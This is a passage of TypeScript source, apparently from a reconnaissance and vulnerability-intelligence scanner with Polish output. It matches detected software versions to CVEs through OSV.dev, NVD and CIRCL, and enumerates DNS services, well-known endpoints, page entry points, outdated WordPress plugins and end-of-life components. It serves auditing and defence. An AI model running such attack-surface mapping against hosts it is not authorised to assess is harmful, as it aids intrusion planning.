  // Packagist (PHP / Composer)
  { names: ["laravel"], ecosystem: "Packagist", pkg: "laravel/framework" },
  { names: ["symfony"], ecosystem: "Packagist", pkg: "symfony/symfony" },
  { names: ["guzzle"], ecosystem: "Packagist", pkg: "guzzlehttp/guzzle" },
  { names: ["monolog"], ecosystem: "Packagist", pkg: "monolog/monolog" },
  { names: ["twig"], ecosystem: "Packagist", pkg: "twig/twig" },
  { names: ["doctrine"], ecosystem: "Packagist", pkg: "doctrine/orm" },
  { names: ["phpunit"], ecosystem: "Packagist", pkg: "phpunit/phpunit" },
  { names: ["slim"], ecosystem: "Packagist", pkg: "slim/slim" },
  { names: ["phpmailer"], ecosystem: "Packagist", pkg: "phpmailer/phpmailer" },
  { names: ["composer"], ecosystem: "Packagist", pkg: "composer/composer" },
  // RubyGems
  { names: ["ruby on rails", "rails"], ecosystem: "RubyGems", pkg: "rails" },
  { names: ["rack"], ecosystem: "RubyGems", pkg: "rack" },
  { names: ["nokogiri"], ecosystem: "RubyGems", pkg: "nokogiri" },
  { names: ["devise"], ecosystem: "RubyGems", pkg: "devise" },
  { names: ["puma"], ecosystem: "RubyGems", pkg: "puma" },
  { names: ["sidekiq"], ecosystem: "RubyGems", pkg: "sidekiq" },
  { names: ["jekyll"], ecosystem: "RubyGems", pkg: "jekyll" },
  { names: ["sinatra"], ecosystem: "RubyGems", pkg: "sinatra" },
  { names: ["faraday"], ecosystem: "RubyGems", pkg: "faraday" },
  { names: ["loofah"], ecosystem: "RubyGems", pkg: "loofah" },
  // Maven (Java)
  { names: ["apache tomcat", "tomcat"], ecosystem: "Maven", pkg: "org.apache.tomcat:tomcat-catalina" },
  { names: ["apache struts", "struts"], ecosystem: "Maven", pkg: "org.apache.struts:struts2-core" },
  { names: ["log4j", "apache log4j"], ecosystem: "Maven", pkg: "org.apache.logging.log4j:log4j-core" },
  { names: ["jackson", "jackson-databind"], ecosystem: "Maven", pkg: "com.fasterxml.jackson.core:jackson-databind" },
];
function osvPackageForTech(name: string): { ecosystem: string; pkg: string } | null {
  const n = name.toLowerCase().replace(/\s+/g, " ").trim();
  for (const m of OSV_PACKAGE_MAP) if (m.names.includes(n)) return { ecosystem: m.ecosystem, pkg: m.pkg };
  return null;
}
function parseOsvSeverity(v: any): string | undefined {
  const db = asStr(v?.database_specific?.severity);
  if (db) return db;
  const first = Array.isArray(v?.severity) ? v.severity.find((s: any) => asStr(s?.score)) : null;
  if (first) return `${asStr(first.type) || "CVSS"} ${String(asStr(first.score)).slice(0, 100)}`;
  return undefined;
}
/** OSV.dev — darmowe API bez klucza: podatności wersji pakietów open-source (GHSA/PyPA/RustSec/Go/OSS-Fuzz itd.). */
async function addOsvIntel(facts: Facts, out: Card[]): Promise<void> {
  facts.osvFindings = [];
  const queries: Array<{ name: string; version: string; ecosystem: string; pkg: string }> = [];
  const seen = new Set<string>();
  for (const t of facts.technologies || []) {
    if (!t.name || !t.version) continue;
    const p = osvPackageForTech(t.name);
    if (!p) continue;
    const key = `${p.ecosystem}:${p.pkg}@${t.version}`.toLowerCase();
    if (seen.has(key)) continue;
    seen.add(key);
    queries.push({ name: t.name, version: t.version, ecosystem: p.ecosystem, pkg: p.pkg });
  }
  if (!queries.length) return;
  const results = await mapLimit(queries.slice(0, 12), 4, async q => {
    const res = await getJson("https://api.osv.dev/v1/query", {
      method: "POST",
      headers: { "content-type": "application/json" },
      body: JSON.stringify({ version: q.version, package: { name: q.pkg, ecosystem: q.ecosystem } }),
    });
    return { q, res };
  });
  facts.osvChecked = results.filter(r => r.res).length;
  const findings = facts.osvFindings!;
  const cveAliases = new Set<string>();
  const rows: Row[] = [];
  let answered = 0;
  for (const { q, res } of results) {
    if (!res) {
      rows.push({ k: `${q.name} ${q.version} (${q.ecosystem}:${q.pkg})`, v: `⚠️ OSV.dev nie odpowiedziało (limit/sieć) — sprawdź ręcznie: ${linkHtml(`https://osv.dev/list?q=${encodeURIComponent(`${q.pkg} ${q.version}`)}`, "OSV.dev — szukaj pakietu")}`, html: true });
      continue;
    }
    answered++;
    const vulns: any[] = Array.isArray(res.vulns) ? res.vulns : [];
    const lines: string[] = [];
    for (const v of vulns) {
      const id = asStr(v?.id);
      if (!id) continue;
      const aliases = uniq(((v?.aliases || []) as any[]).map(asStr).filter(Boolean) as string[]);
      const cves = uniq([id, ...aliases].filter(x => /^CVE-\d{4}-\d+$/i.test(x)).map(x => x.toUpperCase()));
      for (const c of cves) cveAliases.add(c);
      const refs: Array<{ type?: string; url: string }> = ((v?.references || []) as any[])
        .flatMap((r: any) => { const url = asStr(r?.url); return url ? [{ type: asStr(r?.type) || undefined, url }] : []; })
        .slice(0, 8);
      const fixed: string[] = [];
      const allFixed: string[] = [];
      for (const aff of v?.affected || []) {
        const pkgName = asStr(aff?.package?.name) || "";
        const target = pkgName.toLowerCase() === q.pkg.toLowerCase();
        for (const rg of aff?.ranges || []) {
          for (const ev of rg?.events || []) {
            const fx = asStr(ev?.fixed);
            if (fx) { allFixed.push(fx); if (target) fixed.push(fx); }
          }
        }
      }
      const fixedList = uniq(fixed.length ? fixed : allFixed).slice(0, 6);
      const summary = (asStr(v?.summary) || asStr(v?.details)?.replace(/\s+/g, " ") || "").slice(0, 260);
      const severity = parseOsvSeverity(v);
      findings.push({
        name: q.name, version: q.version, ecosystem: q.ecosystem, pkg: q.pkg, id,
        aliases, cves, summary: summary || undefined, severity, fixed: fixedList,
        refs: refs.slice(0, 6), published: asStr(v?.published), modified: asStr(v?.modified),
      });
      const links = refs.slice(0, 3).map(r => linkHtml(r.url, r.type || "źródło")).join(" · ");
      lines.push(`• <b>${esc(id)}</b>${aliases.length ? ` (${esc(aliases.slice(0, 6).join(", "))})` : ""}${severity ? ` · ${esc(severity)}` : ""}${fixedList.length ? ` · poprawka: ${esc(fixedList.join(", "))}` : ""}<br>&nbsp;&nbsp;${esc(summary || "brak opisu")}${links ? `<br>&nbsp;&nbsp;🔗 ${links}` : ""}`);
    }
    rows.push({ k: `${q.name} ${q.version} → ${q.ecosystem}:${q.pkg}`, v: lines.length ? lines.join("<br>") : `✅ Brak znanych podatności w OSV.dev dla ${q.ecosystem}:${q.pkg}@${q.version}.`, html: true });
  }
  if (cveAliases.size) facts.cves = uniq([...(facts.cves || []), ...Array.from(cveAliases)]);
  const intro: Row = {
    k: "Co sprawdzono",
    v: `OSV.dev (Google, darmowe API bez klucza) — ${queries.slice(0, 12).length} pakietów open-source w wykrytych wersjach${results.length > queries.slice(0, 12).length ? ` (pominięto ${results.length - queries.slice(0, 12).length} dalszych — limit zapytań)` : ""}${answered < results.length ? ` · bez odpowiedzi: ${results.length - answered}` : ""}. OSV agreguje GHSA, PyPA, RustSec, Go, OSS-Fuzz i in.; mapowanie technologia→pakiet jest heurystyczne, więc dopasowanie potwierdź na podstawie wersji.${findings.length ? ` Znaleziono ${findings.length} podatności; aliasy CVE dołączono do priorytetyzacji (CVSS/EPSS/KEV/PoC).` : " Brak dopasowań dla sprawdzonych pakietów — to nie dowód braku podatności."}`,
  };
  out.push({ title: "📦 OSV.dev — podatności pakietów open-source (npm / PyPI / Packagist / RubyGems / Maven)", rows: [intro, ...rows] });
}
async function addCpeCveIntel(facts: Facts, out: Card[]): Promise<void> {
  const targets: Array<{ label: string; match: string }> = [];
  const labels = new Set<string>();
  const pushTarget = (label: string, match: string) => {
    const key = label.toLowerCase().replace(/\s+/g, " ").trim();
    if (labels.has(key) || targets.some(t => t.match === match)) return;
    labels.add(key);
    targets.push({ label, match });
  };
  const cpeCandidates: Array<{ label: string; match: string; prio: number }> = [];
  for (const cpe of facts.cpes || []) {
    const parsed = parseCpe(cpe);
    const tokens = cpeTokens(cpe);
    // Shodan CPEs describe applications (a), operating systems (o), or hardware (h).
    // Do not silently turn an OS/device CPE into an application CPE or replace its vendor.
    if (!parsed?.version || !tokens || tokens.part !== "a" || !tokens.vendor || !tokens.product) continue;
    const match = `cpe:2.3:a:${tokens.vendor}:${tokens.product}:${tokens.version}`;
    const hay = `${tokens.vendor} ${tokens.product}`.toLowerCase();
    const prio = /postgres|mysql|maria|mongo|redis|elastic|mssql|oracle|couch|cassandra|influx/.test(hay) ? 0 : /apache|tomcat|nginx|httpd|wordpress|drupal|joomla|magento|jetty|iis/.test(hay) ? 1 : 2;
    cpeCandidates.push({ label: `${parsed.product} ${parsed.version} (CPE: ${tokens.vendor}:${tokens.product})`, match, prio });
  }
  cpeCandidates.sort((a, b) => a.prio - b.prio);
  for (const cand of cpeCandidates) { pushTarget(cand.label, cand.match); if (targets.length >= CONFIG.CPE_CVE_LIMIT) break; }
  if (targets.length < CONFIG.CPE_CVE_LIMIT) {
    for (const t of facts.technologies || []) {
      if (!t.version) continue;
      const key = t.name.toLowerCase();
      const cpePair = TECH_TO_CPE[key];
      if (!cpePair) continue;
      const [vendor, product] = cpePair.split(":");
      const match = `cpe:2.3:a:${vendor}:${product}:${t.version}`;
      pushTarget(`${t.name} ${t.version}`, match);
      if (targets.length >= CONFIG.CPE_CVE_LIMIT) break;
    }
  }
  if (!targets.length) return;
  // CPE_CVE_LIMIT is capped at 3, which stays below NVD's public rate limit,
  // so both lookups can run concurrently instead of sleeping between them.
  const results = await mapLimit(targets, CONFIG.CPE_CVE_LIMIT, async t => {
    const res = await nvdByCpe(t.match);
    let ids = res.ids;
    let fromCircl = false;
    const parts = t.match.split(":");
    const vendor = parts[3] || "";
    const product = (parts[4] || "").replace(/\\./g, "");
    // CIRCL to fallback produktowy: próbujemy go nie tylko przy błędzie NVD, ale też gdy NVD zwróci 0 wyników
    // (NVD potrafi nie mieć wpisu dla danej wersji/CPE, a CIRCL nadal zna CVE produktu).
    if (!ids.length && vendor && product) {
      const circ = await circlByProduct(vendor, product);
      if (circ.length) { ids = circ.slice(0, 12); fromCircl = true; }
    }
    return { t, res, ids, fromCircl, vendor, product };
  });
  const rows: Row[] = [];
  const map: Record<string, string[]> = {};
  const productMap: Record<string, string[]> = {};
  for (const r of results) {
    if (!r) continue;
    const { t, res, ids, fromCircl, vendor, product } = r;
    if (fromCircl) {
      productMap[t.match] = ids;
      // Do wzbogacenia CVE dodajemy ograniczoną próbkę — pełna lista produktowa może obejmować setki starych CVE.
      facts.cves = uniq([...(facts.cves || []), ...ids.slice(0, 10)]);
      rows.push({ k: `${t.label} — CIRCL (produkt, BEZ potwierdzenia wersji)`, v: `NVD ${res.error ? "nie odpowiedziało (limit/błąd)" : "zwróciło 0 wyników dla tej wersji CPE"}; CIRCL zwróciło ${ids.length} CVE dla produktu ${vendor}/${product}. To dopasowanie produktowe — może dotyczyć innych wersji; potwierdź wersję i zakres z opisów CVE. Przykładowe CVE: ${ids.slice(0, 10).join(", ")}${ids.length > 10 ? " …" : ""}` });
    } else if (ids.length) {
      map[t.match] = ids;
      facts.cves = uniq([...(facts.cves || []), ...ids]);
      rows.push({ k: t.label, v: `NVD — wersja pasuje do konfiguracji podatności; ${res.total} wyników. Przykładowe CVE: ${ids.slice(0, 8).join(", ")}${ids.length > 8 ? " …" : ""}` });
    } else if (res.error) {
      rows.push({ k: t.label, v: "⚠️ NVD nie odpowiedziało (limit zapytań), CIRCL też bez wyników — spróbuj ponownie później" });
    } else {
      rows.push({ k: t.label, v: "Brak dopasowań w NVD i CIRCL dla podanej wersji/produktu. To nie potwierdza, że produkt jest wolny od podatności." });
    }
  }
  facts.cpeCves = map;
  facts.productCves = productMap;
  facts.cpeCveCount = uniq(Object.values(map).flat()).length;
  if (facts.cpeCveCount) addRisk(facts, `CPE→CVE×${facts.cpeCveCount}`);
  if (rows.length) out.push({ title: "🎯 CVE dopasowane do aplikacji (CPE→NVD/CIRCL)", rows });
}
async function addEmailInfraIntel(hostname: string, facts: Facts, out: Card[]): Promise<void> {
  const [mx, txt] = await Promise.all([doh(hostname, "MX"), doh(hostname, "TXT")]);
  const mxVals = (mx?.Answer || []).map((a: any) => String(a.data || "")).filter(Boolean);
  const txtVals = txtValues(txt);
  const spf = txtVals.find(v => /^v=spf1/i.test(v)) || "";
  const providers = uniq([...providersFromText(mxVals.join(" "), EMAIL_PROVIDERS), ...providersFromText(spf, EMAIL_PROVIDERS)]);
  const saas: string[] = [];
  for (const v of txtVals) for (const [re, name] of SaaS_VERIFY) if (re.test(v)) saas.push(name);
  const spfIncludes = (spf.match(/include:([^\s]+)/gi) || []).map(s => s.replace(/^include:/i, ""));
  facts.emailProviders = providers;
  facts.saasServices = uniq(saas);
  for (const p of providers) addTech(facts, { name: p, category: "E-mail", source: "MX / SPF" });
  for (const s of facts.saasServices) addTech(facts, { name: s, category: "SaaS / weryfikacja", source: "TXT" });
  const rows: Row[] = [];
  if (mxVals.length) rows.push({ k: "MX", v: mxVals.join(", ").slice(0, 400) });
  if (providers.length) rows.push({ k: "Dostawca e-mail", v: providers.join(", ") });
  if (spfIncludes.length) rows.push({ k: "SPF include", v: spfIncludes.join(", ").slice(0, 400) });
  if (facts.saasServices.length) rows.push({ k: "Weryfikacje SaaS (TXT)", v: facts.saasServices.join(", ") });
  const verif = txtVals.filter(v => /^(google-site-verification|ms=|atlassian-domain-verification|facebook-domain-verification|shopify-verification|stripe-verification|docusign|zoom-verification|adobe-idp|slack-domain|dropbox-domain|apple-domain|cloudflare-verify)/i.test(v));
  if (verif.length) rows.push({ k: "Rekordy TXT (weryfikacja)", v: verif.map(v => v.slice(0, 120)).join(" · ").slice(0, 500) });
  if (rows.length) out.push({ title: "📧 Infrastruktura e-mail / SaaS", rows });
}
const SRV_QUERIES: Array<{ service: string; name: string }> = [
  { service: "SIP/TCP", name: "_sip._tcp" }, { service: "SIP/UDP", name: "_sip._udp" },
  { service: "SIPS/TCP", name: "_sips._tcp" }, { service: "XMPP client", name: "_xmpp-client._tcp" },
  { service: "XMPP server", name: "_xmpp-server._tcp" }, { service: "IMAP", name: "_imap._tcp" },
  { service: "IMAPS", name: "_imaps._tcp" }, { service: "POP3", name: "_pop3._tcp" },
  { service: "POP3S", name: "_pop3s._tcp" }, { service: "SMTP submission", name: "_submission._tcp" },
  { service: "Autodiscover", name: "_autodiscover._tcp" }, { service: "CalDAV", name: "_caldavs._tcp" },
  { service: "CardDAV", name: "_carddavs._tcp" }, { service: "LDAP", name: "_ldap._tcp" },
  { service: "Kerberos", name: "_kerberos._tcp" }, { service: "KPASSWD", name: "_kpasswd._tcp" },
  { service: "Global Catalog", name: "_gc._tcp" }, { service: "KMS/VLMC", name: "_vlmcs._tcp" },
  { service: "SIP federation TLS", name: "_sipfederationtls._tcp" }, { service: "Minecraft", name: "_minecraft._tcp" },
];
async function addDnsServiceIntel(hostname: string, facts: Facts, out: Card[]): Promise<void> {
  const results = await mapLimit(SRV_QUERIES, 6, async (q) => ({ q, d: await doh(`${q.name}.${hostname}`, "SRV") }));
  const records: NonNullable<Facts["srvRecords"]> = [];
  for (const { q, d } of results) {
    for (const a of d?.Answer || []) {
      if (Number(a.type) !== 33 || !a.data) continue;
      const [priority, weight, port, target] = String(a.data).trim().split(/\s+/);
      if (!target) continue;
      records.push({
        service: q.service, target: String(target).replace(/\.$/, ""),
        port: Number(port) || 0, priority: Number(priority) || 0, weight: Number(weight) || 0,
      });
    }
  }
  if (records.length) {
    facts.srvRecords = records;
    out.push({ title: "📡 DNS SRV — odkryte usługi", rows: records.map(r => ({
      k: r.service, v: `${r.target}:${r.port} · prio ${r.priority} · waga ${r.weight}`,
    })) });
  }
  const [httpsResp, tlsaResp] = await Promise.all([
    doh(hostname, "HTTPS"),
    doh(`_443._tcp.${hostname}`, "TLSA"),
  ]);
  const https: string[] = (httpsResp?.Answer || []).filter((a: any) => Number(a.type) === 65).map((a: any) => String(a.data || "")).filter(Boolean);
  const tlsa: string[] = (tlsaResp?.Answer || []).filter((a: any) => Number(a.type) === 52).map((a: any) => String(a.data || "")).filter(Boolean);
  if (https.length) {
    facts.httpsRecords = https;
    if (https.some(h => /(^|\s|,)alpn=[^ ]*h3/i.test(h))) addTech(facts, { name: "HTTP/3 (QUIC)", category: "Protokół", source: "DNS HTTPS" });
    if (https.some(h => /alpn=[^ ]*h2/i.test(h))) addTech(facts, { name: "HTTP/2", category: "Protokół", source: "DNS HTTPS" });
  }
  if (tlsa.length) facts.tlsaRecords = tlsa;
  if (https.length || tlsa.length) {
    const rows: Row[] = [];
    if (https.length) rows.push({ k: "HTTPS / SVCB", v: https.slice(0, 6).join(" · ") });
    if (tlsa.length) rows.push({ k: "TLSA (443)", v: tlsa.slice(0, 6).join(" · ") });
    out.push({ title: "📡 DNS HTTPS / TLSA", rows });
  }
}
const WELL_KNOWN_PATHS: Array<{ path: string; kind: "json" | "text" | "xml" }> = [
  { path: "/.well-known/openid-configuration", kind: "json" },
  { path: "/.well-known/oauth-authorization-server", kind: "json" },
  { path: "/.well-known/change-password", kind: "text" },
  { path: "/.well-known/assetlinks.json", kind: "json" },
  { path: "/.well-known/apple-app-site-association", kind: "json" },
  { path: "/wp-json/", kind: "json" },
  { path: "/readme.html", kind: "text" },
  { path: "/sitemap.xml", kind: "xml" },
];
function tryParseJson(body: string): any | null {
  const trimmed = body.trim();
  const start = trimmed.indexOf("{");
  const arrStart = trimmed.indexOf("[");
  const idx = start < 0 ? arrStart : (arrStart < 0 ? start : Math.min(start, arrStart));
  if (idx < 0) return null;
  const slice = trimmed.slice(idx);
  try { return JSON.parse(slice); } catch {}
  const lastObj = Math.max(slice.lastIndexOf("}"), slice.lastIndexOf("]"));
  if (lastObj > 0) { try { return JSON.parse(slice.slice(0, lastObj + 1)); } catch {} }
  return null;
}
async function addWellKnownIntel(hostname: string, facts: Facts, out: Card[]): Promise<void> {
  const results = await mapLimit(WELL_KNOWN_PATHS, 8, async (item) => ({ item, body: await jinaText(`https://${hostname}${item.path}`) }));
  const found: NonNullable<Facts["wellKnown"]> = [];
  const rows: Row[] = [];
  for (const { item, body } of results) {
    if (!body) continue;
    const text = body.trim();
    if (!text || /not found|does not exist|404/i.test(text.slice(0, 120))) continue;
    if (item.kind === "json") {
      const json = tryParseJson(text);
      if (json) {
        const detailBits: string[] = [];
        if (json.issuer) detailBits.push(`issuer: ${json.issuer}`);
        if (json.authorization_endpoint) detailBits.push(`authorize: ${json.authorization_endpoint}`);
        if (json.token_endpoint) detailBits.push(`token: ${json.token_endpoint}`);
        if (json.jwks_uri) detailBits.push(`jwks: ${json.jwks_uri}`);
        if (Array.isArray(json.grant_types_supported)) detailBits.push(`grant: ${json.grant_types_supported.join("/")}`);
        if (Array.isArray(json.scopes_supported)) detailBits.push(`scopes: ${json.scopes_supported.slice(0, 12).join(" ")}`);
        if (Array.isArray(json)) {
          for (const entry of json.slice(0, 6)) {
            if (entry?.target?.package_name || entry?.target?.sha256_cert_fingerprints) {
              detailBits.push(`${entry.target.package_name || "?"} [${(entry.target.sha256_cert_fingerprints || []).map((s: string) => String(s).slice(0, 16)).join(",")}]`);
            } else if (entry?.applinks?.details) {
              for (const d of entry.applinks.details.slice(0, 6)) detailBits.push(`${d.appID || "?"} → ${(d.paths || d.components?.map((c: any) => c["/"] ) || []).slice(0, 8).join(" ")}`);
            }
          }
        }
        if (/wp-json/i.test(item.path)) {
          if (json.name) detailBits.push(`site: ${json.name}`);
          if (json.description) detailBits.push(`opis: ${String(json.description).slice(0, 120)}`);
          if (Array.isArray(json.namespaces)) detailBits.push(`namespaces: ${json.namespaces.slice(0, 12).join(", ")}`);
          if (Array.isArray(json.routes)) detailBits.push(`endpointy: ${json.routes.length}`);
          addTech(facts, { name: "WordPress REST API", category: "CMS", source: "/wp-json/" });
        }
        found.push({ path: item.path, status: "200 JSON", detail: detailBits.join(" · ").slice(0, 600) });
        rows.push({ k: item.path, v: detailBits.length ? detailBits.join(" · ").slice(0, 700) : "✅ JSON (bez rozpoznanych pól)" });
        if (/openid-configuration/i.test(item.path)) addTech(facts, { name: "OpenID Connect", category: "Uwierzytelnianie", source: "well-known" });
        if (/oauth-authorization-server/i.test(item.path)) addTech(facts, { name: "OAuth 2.0 Authorization Server", category: "Uwierzytelnianie", source: "well-known" });
        if (/assetlinks\.json/i.test(item.path)) addTech(facts, { name: "Android App Links", category: "Aplikacja mobilna", source: "well-known" });
        if (/apple-app-site-association/i.test(item.path)) addTech(facts, { name: "Apple Universal Links", category: "Aplikacja mobilna", source: "well-known" });
      } else if (text.length > 2) {
        found.push({ path: item.path, status: "200 (nie-JSON)", detail: text.slice(0, 200) });
        rows.push({ k: item.path, v: text.slice(0, 400) });
      }
    } else if (item.kind === "xml") {
      const locs = Array.from(text.matchAll(/<loc>\s*([^<\s]+)\s*<\/loc>/gi)).map(m => m[1]);
      if (locs.length) {
        found.push({ path: item.path, status: `200 XML (${locs.length} URL)`, detail: locs.slice(0, 10).join(", ") });
        rows.push({ k: "sitemap.xml", v: `${locs.length} URL: ${locs.slice(0, 15).join(", ")}` });
        facts.sitemaps = uniq([...(facts.sitemaps || []), ...locs]);
      }
    } else {
      if (text.length > 2) {
        found.push({ path: item.path, status: "200", detail: text.slice(0, 200) });
        rows.push({ k: item.path, v: text.slice(0, 300) });
        if (/readme\.html/i.test(item.path) && /wordpress/i.test(text)) {
          const ver = /Version\s+([\d.]+)/i.exec(text)?.[1];
          addTech(facts, { name: "WordPress", version: ver, category: "CMS", source: `/readme.html${ver ? ` (wersja ${ver})` : ""}` });
        }
        if (/change-password/i.test(item.path)) addTech(facts, { name: "Zmiana hasła (well-known)", category: "Bezpieczeństwo", source: "well-known" });
      }
    }
  }
  if (found.length) {
    facts.wellKnown = found;
    out.push({ title: "📚 Well-known — konfiguracje i assety", rows });
  }
}
async function addPageLinksIntel(hostname: string | undefined, ip: string, facts: Facts, out: Card[]): Promise<void> {
  const target = hostname ? `https://${hostname}` : `http://${ip}`;
  const txt = await getText(`https://api.hackertarget.com/pagelinks/?q=${encodeURIComponent(target)}`, 20000);
  if (!txt) return;
  const raw = txt.trim();
  if (!raw || /API count exceeded|no links found|valid key required|page not found/i.test(raw.slice(0, 140))) return;
  const links = uniq(raw.split(/\r?\n/).map(s => s.trim()).filter(s => /^https?:\/\//i.test(s)));
  if (!links.length) return;
  const host = (hostname || "").toLowerCase();
  const isInternal = (l: string) => { try { const h = new URL(l).hostname.toLowerCase(); return !!host && (h === host || h.endsWith(`.${host}`)); } catch { return false; } };
  const internal = links.filter(isInternal);
  const externalHosts = uniq(links.filter(l => !isInternal(l)).map(l => { try { return new URL(l).hostname; } catch { return ""; } }).filter(Boolean));
  facts.entryPoints = uniq([...(facts.entryPoints || []), ...internal.slice(0, 60)]);
  if (externalHosts.length) facts.externalHosts = uniq([...(facts.externalHosts || []), ...externalHosts.slice(0, 40)]);
  const rows: Row[] = [
    { k: "Linki na stronie", v: String(links.length) },
    { k: "Wewnętrzne", v: internal.slice(0, 30).join(" · ") || "—" },
    { k: "Zewnętrzne hosty", v: externalHosts.slice(0, 30).join(", ") || "—" },
  ];
  out.push({ title: "🕸️ HackerTarget — linki / punkty wejścia", rows });
}
const EOL_SLUGS: Record<string, string> = {
  "nginx": "nginx", "apache http server": "apache-http-server", "apache": "apache-http-server",
  "php": "php", "wordpress": "wordpress", "drupal": "drupal", "joomla": "joomla",
  "laravel": "laravel", "symfony": "symfony", "django": "django", "ruby on rails": "rails",
  "node.js": "nodejs", "nodejs": "nodejs", "express.js": "express", "next.js": "nextjs",
  "react": "react", "angular": "angular", "vue.js": "vue", "jquery": "jquery",
  "mysql": "mysql", "mariadb": "mariadb", "postgresql": "postgresql", "redis": "redis",
  "mongodb": "mongodb", "elasticsearch": "elasticsearch", "kubernetes": "kubernetes",
  "docker": "docker-engine", "openssl": "openssl", "apache tomcat": "tomcat", "tomcat": "tomcat",
  "caddy": "caddy", "apache kafka": "apache-kafka", "apache cassandra": "apache-cassandra",
  "apache activemq": "apache-activemq", "apache subversion": "apache-subversion",
  "python": "python", "ruby": "ruby", "magento": "magento", "phpmyadmin": "phpmyadmin",
};
function versionParts(v?: string): number[] {
  return String(v || "").split(/[^\d]+/).filter(Boolean).slice(0, 4).map(n => Number(n) || 0);
}
function cmpVersion(a: string, b: string): number {
  const pa = versionParts(a), pb = versionParts(b);
  for (let i = 0; i < Math.max(pa.length, pb.length); i++) {
    const d = (pa[i] || 0) - (pb[i] || 0);
    if (d) return d;
  }
  return 0;
}
function wpAssetsFromPage(facts: Facts): { plugins: Map<string, string>; themes: Map<string, string> } {
  const plugins = new Map<string, string>();
  const themes = new Map<string, string>();
  const assets = uniq([...(facts.pageInfo?.assets || []), ...(facts.pageInfo?.internalLinks || [])]);
  for (const asset of assets) {
    const m = /\/wp-content\/(plugins|themes)\/([^/?#]+)\/[^?#]*\?(?:[^#]*&)?ver=([\w.+-]+)/i.exec(asset);
    if (!m) continue;
    const [, kind, slug, ver] = m;
    const map = kind.toLowerCase() === "plugins" ? plugins : themes;
    if (!map.has(slug) || cmpVersion(ver, map.get(slug)!) > 0) map.set(slug, ver);
  }
  return { plugins, themes };
}
async function addWpFreshnessIntel(facts: Facts, out: Card[]): Promise<void> {
  const { plugins, themes } = wpAssetsFromPage(facts);
  if (!plugins.size && !themes.size) return;
  const targets: Array<{ kind: "plugin" | "theme"; slug: string; detected: string }> = [
    ...Array.from(plugins.entries()).slice(0, 12).map(([slug, ver]) => ({ kind: "plugin" as const, slug, detected: ver })),
    ...Array.from(themes.entries()).slice(0, 6).map(([slug, ver]) => ({ kind: "theme" as const, slug, detected: ver })),
  ];
  const results = await mapLimit(targets, 4, async target => {
    const action = target.kind === "plugin" ? "plugin_information" : "theme_information";
    const base = target.kind === "plugin" ? "plugins" : "themes";
    const data = await getJson(`https://api.wordpress.org/${base}/info/1.2/?action=${action}&request%5Bslug%5D=${encodeURIComponent(target.slug)}`);
    return { target, data: data && !data.error ? data : null };
  });
  const checks: NonNullable<Facts["wpChecks"]> = [];
  for (const { target, data } of results) {
    if (!data) continue;
    const latest = asStr(data.version);
    const outdated = latest ? cmpVersion(target.detected, latest) < 0 : undefined;
    checks.push({
      kind: target.kind, slug: target.slug, detected: target.detected,
      latest, lastUpdated: asStr(data.last_updated)?.slice(0, 10), tested: asStr(data.tested),
      outdated,
    });
  }
  if (!checks.length) return;
  facts.wpChecks = checks;
  const outdated = checks.filter(c => c.outdated);
  if (outdated.length) addRisk(facts, `Nieaktualne WP×${outdated.length}`);
  const rows: Row[] = [
    { k: "Zakres", v: `Sprawdzono ${checks.length} komponentów WordPress w publicznym katalogu wordpress.org (wtyczki i motywy). Wykryta wersja pochodzi z parametru ?ver= w HTML i może być nadpisana.` },
  ];
  const lines = checks.map(c => {
    const bits = [
      `${c.kind === "plugin" ? "wtyczka" : "motyw"} ${c.slug}`,
      `wykryta: ${c.detected}`,
      c.latest && `najnowsza: ${c.latest}`,
      c.outdated === true ? "🔴 nieaktualna" : c.outdated === false ? "✅ aktualna (lub nowsza)" : "",
      c.lastUpdated && `aktualizacja: ${c.lastUpdated}`,
      c.tested && `testowana z WP ${c.tested}`,
    ].filter(Boolean);
    return `• ${bits.join(" · ")}${c.outdated ? `\n   ${linkHtml(`https://wordpress.org/plugins/${encodeURIComponent(c.slug)}/`, "wtyczka w katalogu")} · ${linkHtml(`https://www.wpscan.com/plugin/${encodeURIComponent(c.slug)}`, "WPScan — podatności")}` : ""}`;
  });
  if (lines.length) rows.push({ k: "Wtyczki / motywy — porównanie wersji", v: lines.join("\n"), html: checks.some(c => c.outdated) });
  const stale = checks.filter(c => c.lastUpdated && daysSince(c.lastUpdated) !== undefined && (daysSince(c.lastUpdated) || 0) > 730);
  if (stale.length) rows.push({ k: "Brak aktualizacji > 2 lata", v: stale.map(c => `${c.slug} — ostatnia aktualizacja ${c.lastUpdated} (${c.kind})`).join("\n") + "\nPorzucone wtyczki/motywy rzadko dostają poprawki bezpieczeństwa — rozważ zastąpienie." });
  rows.push({ k: "Jak interpretować", v: "Katalog wordpress.org podaje najnowszą wersję publiczną. Wykryta wersja z ?ver= może być nieaktualna, zafałszowana lub dotyczyć innego pliku. Brak wpisu oznacza, że wtyczka nie jest w publicznym katalogu (premium/własna) — wtedy sprawdź źródło dostawcy i jej historię zmian." });
  out.push({ title: "🧩 WordPress — aktualność wtyczek / motywów", rows });
}
async function addEolIntel(facts: Facts, out: Card[]): Promise<void> {
  const picked = new Map<string, { slug: string; label: string; version: string }>();
  for (const t of facts.technologies || []) {
    if (!t.version) continue;
    const slug = EOL_SLUGS[t.name.toLowerCase().trim()];
    if (!slug || picked.has(slug)) continue;
    picked.set(slug, { slug, label: t.name, version: t.version });
  }
  const items = Array.from(picked.values()).slice(0, 8);
  if (!items.length) return;
  const results = await mapLimit(items, 8, async (item) => ({ item, data: await getJson(`https://endoflife.date/api/${item.slug}.json`) }));
  const rows: Row[] = [];
  const eolStatus: NonNullable<Facts["eolStatus"]> = [];
  let eolCount = 0;
  for (const { item, data } of results) {
    if (!Array.isArray(data) || !data.length) continue;
    const vp = versionParts(item.version);
    if (!vp.length) continue;
    const cycle = data.find((c: any) => {
      const cp = versionParts(String(c.cycle));
      return cp.length && vp.length && cp[0] === vp[0] && (cp[1] ?? vp[1]) === (vp[1] ?? cp[1]);
    }) || data.find((c: any) => String(c.cycle).startsWith(String(vp[0])));
    if (!cycle) continue;
    const bits: string[] = [];
    const eol = cycle.eol;
    const eolDays = typeof eol === "string" ? daysUntil(eol) : undefined;
    let supported = true;
    let eolLabel: string | undefined;
    if (eol === true) { bits.push(`cykl ${cycle.cycle}: 🔴 EOL`); eolCount++; supported = false; }
    else if (typeof eol === "string") {
      eolLabel = eol;
      if (eolDays !== undefined && eolDays < 0) { bits.push(`cykl ${cycle.cycle}: 🔴 EOL od ${eol}`); eolCount++; supported = false; }
      else bits.push(`cykl ${cycle.cycle}: EOL ${eol}${eolDays !== undefined ? ` (za ${eolDays} dni)` : ""}`);
